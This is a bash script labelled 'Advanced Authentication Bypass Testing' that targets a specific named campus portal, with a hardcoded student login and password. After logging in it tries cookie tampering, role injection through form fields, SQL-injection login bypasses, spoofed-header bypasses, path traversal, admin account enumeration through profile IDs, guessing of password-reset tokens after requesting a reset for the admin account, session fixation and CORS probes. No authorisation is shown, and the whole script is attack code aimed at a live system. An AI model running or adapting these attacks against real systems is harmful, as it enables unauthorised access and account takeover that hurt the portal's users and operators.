#!/bin/bash

BASE_URL="https://portal.cloudcampus24.com"
USERNAME="DHA570292@dcc"
PASSWORD="Byazid129"
COOKIE_FILE="auth_cookies.txt"
OUTPUT_FILE="auth_bypass_results.txt"

echo "========================================" | tee "$OUTPUT_FILE"
echo "Advanced Authentication Bypass Testing" | tee -a "$OUTPUT_FILE"
echo "Target: $BASE_URL" | tee -a "$OUTPUT_FILE"
echo "Date: $(date)" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"

# Login
echo -e "\n[+] Logging in..." | tee -a "$OUTPUT_FILE"
LOGIN_RESPONSE=$(curl -s -c "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login")
CSRF_TOKEN=$(echo "$LOGIN_RESPONSE" | grep -oP '__RequestVerificationToken" type="hidden" value="\K[^"]+' | head -1)

curl -s -b "$COOKIE_FILE" -c "$COOKIE_FILE" \
  -X POST "${BASE_URL}/UserAuth/Login" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "UserName=${USERNAME}&Password=${PASSWORD}&__RequestVerificationToken=${CSRF_TOKEN}" \
  > /dev/null

echo "[+] Authenticated" | tee -a "$OUTPUT_FILE"

# ============================================
# 1. ASP.NET AUTHENTICATION COOKIE MANIPULATION
# ============================================
echo -e "\n[1] ASP.NET Authentication Cookie Analysis" | tee -a "$OUTPUT_FILE"
echo "===========================================" | tee -a "$OUTPUT_FILE"

# Extract the authentication cookie
AUTH_COOKIE=$(grep ".ASPXAUTH" "$COOKIE_FILE" | awk '{print $NF}')
echo "[*] Auth Cookie Length: ${#AUTH_COOKIE}" | tee -a "$OUTPUT_FILE"
echo "[*] Auth Cookie (first 80 chars): ${AUTH_COOKIE:0:80}" | tee -a "$OUTPUT_FILE"

# Try to decode the cookie (it's usually encrypted)
echo -e "\n[*] Attempting Base64 decode..." | tee -a "$OUTPUT_FILE"
echo "$AUTH_COOKIE" | base64 -d 2>/dev/null | xxd | head -5 | tee -a "$OUTPUT_FILE"

# Try URL decoding
echo -e "\n[*] URL decoded cookie:" | tee -a "$OUTPUT_FILE"
printf '%b' "${AUTH_COOKIE//%/\\x}" | xxd | head -5 | tee -a "$OUTPUT_FILE"

# ============================================
# 2. FORMS AUTHENTICATION TICKET TAMPERING
# ============================================
echo -e "\n[2] Forms Authentication Ticket Tampering" | tee -a "$OUTPUT_FILE"
echo "==========================================" | tee -a "$OUTPUT_FILE"

# Try modifying the cookie structure
echo "[*] Testing cookie modifications..." | tee -a "$OUTPUT_FILE"

# Test 1: Append admin indicators
modified_cookies=(
    "${AUTH_COOKIE}admin"
    "${AUTH_COOKIE}Admin@dcc"
    "admin${AUTH_COOKIE}"
    "${AUTH_COOKIE%%=*}=Admin@dcc"
)

for mod_cookie in "${modified_cookies[@]}"; do
    echo "[*] Testing modified cookie: ${mod_cookie:0:50}..." | tee -a "$OUTPUT_FILE"

    RESPONSE=$(curl -s -w "\n%{http_code}" \
        --cookie ".ASPXAUTH=${mod_cookie}" \
        "${BASE_URL}/Admin")

    HTTP_CODE=$(echo "$RESPONSE" | tail -1)
    echo "Response code: $HTTP_CODE" | tee -a "$OUTPUT_FILE"

    if [ "$HTTP_CODE" = "200" ]; then
        echo "[!] CRITICAL - Admin access with modified cookie!" | tee -a "$OUTPUT_FILE"
        echo "$RESPONSE" | head -20 | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 3. ROLE MANIPULATION VIA HIDDEN FIELDS
# ============================================
echo -e "\n[3] Role Manipulation via Hidden Fields" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"

# Get a fresh CSRF token
PROFILE_PAGE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=DHA570292@dcc")
CSRF_FRESH=$(echo "$PROFILE_PAGE" | grep -oP '__RequestVerificationToken.*?value="\K[^"]+' | head -1)

role_payloads=(
    "Role=Admin"
    "Role=Teacher"
    "Roles=Admin,Teacher"
    "IsAdmin=true"
    "IsTeacher=true"
    "RoleId=1"
    "RoleId=2"
    "UserRole=Admin"
    "AccountType=Admin"
    "Permission=Admin"
    "Level=9"
    "Privilege=Admin"
)

for payload in "${role_payloads[@]}"; do
    echo "[*] Testing payload: $payload" | tee -a "$OUTPUT_FILE"

    RESPONSE=$(curl -s -b "$COOKIE_FILE" \
        -X POST "${BASE_URL}/UserProfile/Update" \
        -d "${payload}&Name=Test&__RequestVerificationToken=${CSRF_FRESH}")

    # Check if role was accepted
    VERIFY=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=DHA570292@dcc")

    if echo "$VERIFY" | grep -qi "admin\|teacher"; then
        echo "[!] POSSIBLE SUCCESS - Role might be changed!" | tee -a "$OUTPUT_FILE"
        echo "$VERIFY" | grep -i "role\|admin\|teacher" | head -5 | tee -a "$OUTPUT_FILE"
    fi

    # Try accessing admin panel
    ADMIN_ACCESS=$(curl -s -o /dev/null -w "%{http_code}" -b "$COOKIE_FILE" "${BASE_URL}/Admin")
    if [ "$ADMIN_ACCESS" = "200" ]; then
        echo "[!] CRITICAL - Admin panel accessible after role injection!" | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 4. SQL INJECTION IN AUTHENTICATION
# ============================================
echo -e "\n[4] SQL Injection in Authentication Flow" | tee -a "$OUTPUT_FILE"
echo "==========================================" | tee -a "$OUTPUT_FILE"

# Advanced SQL injection for authentication bypass
auth_sqli_payloads=(
    "Admin@dcc' OR '1'='1"
    "Admin@dcc' OR 1=1--"
    "Admin@dcc' OR 'a'='a"
    "Admin@dcc'--"
    "Admin@dcc' #"
    "Admin@dcc' /*"
    "Admin@dcc' OR UserName='Admin@dcc"
    "' OR UserName LIKE 'Admin%'--"
    "' OR UserName IN ('Admin@dcc')--"
    "' UNION SELECT 'Admin@dcc','known_hash',1,1--"
)

for payload in "${auth_sqli_payloads[@]}"; do
    echo "[*] Testing SQL payload: ${payload:0:40}..." | tee -a "$OUTPUT_FILE"

    # Get fresh login page
    LOGIN_PAGE=$(curl -s -c "temp_cookies.txt" "${BASE_URL}/UserAuth/Login")
    LOGIN_CSRF=$(echo "$LOGIN_PAGE" | grep -oP '__RequestVerificationToken" type="hidden" value="\K[^"]+' | head -1)

    # Try login with SQLi
    LOGIN_RESULT=$(curl -s -L -b "temp_cookies.txt" -c "temp_cookies.txt" \
        -X POST "${BASE_URL}/UserAuth/Login" \
        -d "UserName=${payload}&Password=anything&__RequestVerificationToken=${LOGIN_CSRF}")

    # Check if we got authenticated
    if echo "$LOGIN_RESULT" | grep -qi "welcome\|dashboard\|profile"; then
        echo "[!] POSSIBLE SQL INJECTION SUCCESS!" | tee -a "$OUTPUT_FILE"
        echo "$LOGIN_RESULT" | grep -i "welcome\|admin\|user" | head -5 | tee -a "$OUTPUT_FILE"

        # Try to access admin area
        ADMIN_TEST=$(curl -s -b "temp_cookies.txt" "${BASE_URL}/Admin")
        if echo "$ADMIN_TEST" | grep -qi "admin\|dashboard"; then
            echo "[!] CRITICAL - Admin access via SQL injection!" | tee -a "$OUTPUT_FILE"
        fi
    fi
done

# ============================================
# 5. AUTHENTICATION BYPASS VIA HEADERS
# ============================================
echo -e "\n[5] Authentication Bypass via Headers" | tee -a "$OUTPUT_FILE"
echo "=======================================" | tee -a "$OUTPUT_FILE"

bypass_headers=(
    "X-Original-User: Admin@dcc"
    "X-Forwarded-User: Admin@dcc"
    "X-User: Admin@dcc"
    "X-Auth-User: Admin@dcc"
    "User: Admin@dcc"
    "X-Forwarded-For: 127.0.0.1"
    "X-Real-IP: 127.0.0.1"
    "Client-IP: 127.0.0.1"
    "X-Client-IP: 127.0.0.1"
    "True-Client-IP: 127.0.0.1"
    "X-ProxyUser-Dn: Admin@dcc"
)

for header in "${bypass_headers[@]}"; do
    echo "[*] Testing header: $header" | tee -a "$OUTPUT_FILE"

    RESPONSE=$(curl -s -w "\n%{http_code}" \
        -H "$header" \
        "${BASE_URL}/Admin")

    HTTP_CODE=$(echo "$RESPONSE" | tail -1)
    BODY=$(echo "$RESPONSE" | head -n -1)

    echo "Response: $HTTP_CODE" | tee -a "$OUTPUT_FILE"

    if [ "$HTTP_CODE" = "200" ] && echo "$BODY" | grep -qi "admin\|dashboard"; then
        echo "[!] CRITICAL - Header-based bypass successful!" | tee -a "$OUTPUT_FILE"
        echo "$BODY" | head -10 | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 6. PATH TRAVERSAL IN AUTHENTICATION
# ============================================
echo -e "\n[6] Path Traversal in Authentication Endpoints" | tee -a "$OUTPUT_FILE"
echo "===============================================" | tee -a "$OUTPUT_FILE"

path_traversal=(
    "/UserAuth/../../Admin/Login"
    "/UserAuth/../Admin"
    "/UserAuth/%2e%2e/Admin"
    "//Admin"
    "/./Admin/./."
    "/Admin;.aspx"
    "/Admin.aspx;.jpg"
)

for path in "${path_traversal[@]}"; do
    echo "[*] Testing path: $path" | tee -a "$OUTPUT_FILE"

    RESPONSE=$(curl -s -o /dev/null -w "%{http_code}" -b "$COOKIE_FILE" "${BASE_URL}${path}")
    echo "Response: $RESPONSE" | tee -a "$OUTPUT_FILE"

    if [ "$RESPONSE" = "200" ]; then
        echo "[!] Path accessible: $path" | tee -a "$OUTPUT_FILE"
        curl -s -b "$COOKIE_FILE" "${BASE_URL}${path}" | head -20 | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 7. ACCOUNT ENUMERATION
# ============================================
echo -e "\n[7] Account Enumeration for Admin Users" | tee -a "$OUTPUT_FILE"
echo "=========================================" | tee -a "$OUTPUT_FILE"

# Try common admin usernames
admin_users=(
    "admin@dcc"
    "Admin@dcc"
    "ADMIN@dcc"
    "administrator@dcc"
    "root@dcc"
    "sysadmin@dcc"
    "teacher@dcc"
    "TEACHER001@dcc"
    "TEACHER002@dcc"
    "FAC001@dcc"
    "FAC002@dcc"
    "principal@dcc"
    "dean@dcc"
)

for user in "${admin_users[@]}"; do
    echo "[*] Testing user: $user" | tee -a "$OUTPUT_FILE"

    # Try to access their profile via IDOR
    RESPONSE=$(curl -s -w "\n%{http_code}\n" -b "$COOKIE_FILE" \
        "${BASE_URL}/UserProfile/ProfileFull?id=${user}")

    HTTP_CODE=$(echo "$RESPONSE" | tail -1)
    BODY=$(echo "$RESPONSE" | head -n -1)

    echo "Response: $HTTP_CODE" | tee -a "$OUTPUT_FILE"

    if [ "$HTTP_CODE" = "200" ]; then
        echo "[+] User exists: $user" | tee -a "$OUTPUT_FILE"

        # Extract any visible information
        echo "$BODY" | grep -oP "Name|Email|Phone|Department" | head -5 | tee -a "$OUTPUT_FILE"

        # Check if role is visible
        if echo "$BODY" | grep -qi "admin\|teacher\|faculty"; then
            echo "[!] Role information leaked!" | tee -a "$OUTPUT_FILE"
            echo "$BODY" | grep -i "role\|admin\|teacher" | head -3 | tee -a "$OUTPUT_FILE"
        fi
    fi
done

# ============================================
# 8. PASSWORD RESET TOKEN MANIPULATION
# ============================================
echo -e "\n[8] Password Reset Token Manipulation" | tee -a "$OUTPUT_FILE"
echo "=======================================" | tee -a "$OUTPUT_FILE"

# Check password reset functionality
echo "[*] Checking password reset endpoint..." | tee -a "$OUTPUT_FILE"
RESET_PAGE=$(curl -s "${BASE_URL}/UserAuth/ForgotPassword")
RESET_STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${BASE_URL}/UserAuth/ForgotPassword")

echo "Reset page status: $RESET_STATUS" | tee -a "$OUTPUT_FILE"

if [ "$RESET_STATUS" = "200" ]; then
    # Try to request reset for admin
    RESET_CSRF=$(echo "$RESET_PAGE" | grep -oP '__RequestVerificationToken.*?value="\K[^"]+' | head -1)

    RESET_RESULT=$(curl -s -X POST "${BASE_URL}/UserAuth/ForgotPassword" \
        -d "Email=Admin@dcc&__RequestVerificationToken=${RESET_CSRF}")

    echo "[*] Password reset requested for Admin@dcc" | tee -a "$OUTPUT_FILE"

    # Try predictable tokens
    predictable_tokens=(
        "123456"
        "000000"
        "111111"
        "Admin@dcc"
        "$(echo -n 'Admin@dcc' | md5sum | cut -d' ' -f1)"
        "$(date +%Y%m%d)"
    )

    for token in "${predictable_tokens[@]}"; do
        echo "[*] Testing token: $token" | tee -a "$OUTPUT_FILE"

        TOKEN_TEST=$(curl -s -o /dev/null -w "%{http_code}" \
            "${BASE_URL}/UserAuth/ResetPassword?token=${token}&user=Admin@dcc")

        echo "Response: $TOKEN_TEST" | tee -a "$OUTPUT_FILE"

        if [ "$TOKEN_TEST" = "200" ]; then
            echo "[!] CRITICAL - Valid reset token found: $token" | tee -a "$OUTPUT_FILE"
        fi
    done
fi

# ============================================
# 9. SESSION FIXATION
# ============================================
echo -e "\n[9] Testing Session Fixation" | tee -a "$OUTPUT_FILE"
echo "==============================" | tee -a "$OUTPUT_FILE"

# Create a session ID before authentication
echo "[*] Creating pre-auth session..." | tee -a "$OUTPUT_FILE"
PRE_AUTH_SESSION=$(curl -s -c "preauth_cookies.txt" "${BASE_URL}/UserAuth/Login")
PRE_SESSION_ID=$(grep "ASP.NET_SessionId" "preauth_cookies.txt" | awk '{print $NF}')

echo "Pre-auth session ID: $PRE_SESSION_ID" | tee -a "$OUTPUT_FILE"

# Try to authenticate with the pre-set session
PRE_CSRF=$(echo "$PRE_AUTH_SESSION" | grep -oP '__RequestVerificationToken" type="hidden" value="\K[^"]+' | head -1)

curl -s -b "preauth_cookies.txt" -c "preauth_cookies.txt" \
    -X POST "${BASE_URL}/UserAuth/Login" \
    -d "UserName=${USERNAME}&Password=${PASSWORD}&__RequestVerificationToken=${PRE_CSRF}" \
    > /dev/null

# Check if session ID remained the same
POST_SESSION_ID=$(grep "ASP.NET_SessionId" "preauth_cookies.txt" | awk '{print $NF}')
echo "Post-auth session ID: $POST_SESSION_ID" | tee -a "$OUTPUT_FILE"

if [ "$PRE_SESSION_ID" = "$POST_SESSION_ID" ]; then
    echo "[!] VULNERABILITY - Session fixation possible (session ID unchanged after auth)" | tee -a "$OUTPUT_FILE"
else
    echo "[+] Session ID regenerated after authentication (secure)" | tee -a "$OUTPUT_FILE"
fi

# ============================================
# 10. CORS MISCONFIGURATION
# ============================================
echo -e "\n[10] Testing CORS Misconfiguration" | tee -a "$OUTPUT_FILE"
echo "===================================" | tee -a "$OUTPUT_FILE"

malicious_origins=(
    "http://evil.com"
    "http://dcc-evil.com"
    "http://portal.cloudcampus24.com.evil.com"
    "null"
)

for origin in "${malicious_origins[@]}"; do
    echo "[*] Testing origin: $origin" | tee -a "$OUTPUT_FILE"

    CORS_RESPONSE=$(curl -s -I -H "Origin: $origin" "${BASE_URL}/UserProfile/ProfileFull?id=DHA570292@dcc")

    if echo "$CORS_RESPONSE" | grep -q "Access-Control-Allow-Origin: $origin"; then
        echo "[!] VULNERABILITY - CORS allows origin: $origin" | tee -a "$OUTPUT_FILE"
    fi

    if echo "$CORS_RESPONSE" | grep -q "Access-Control-Allow-Credentials: true"; then
        echo "[!] CRITICAL - CORS allows credentials from: $origin" | tee -a "$OUTPUT_FILE"
    fi
done

echo -e "\n========================================" | tee -a "$OUTPUT_FILE"
echo "Authentication Bypass Testing Complete" | tee -a "$OUTPUT_FILE"
echo "Results saved to: $OUTPUT_FILE" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"
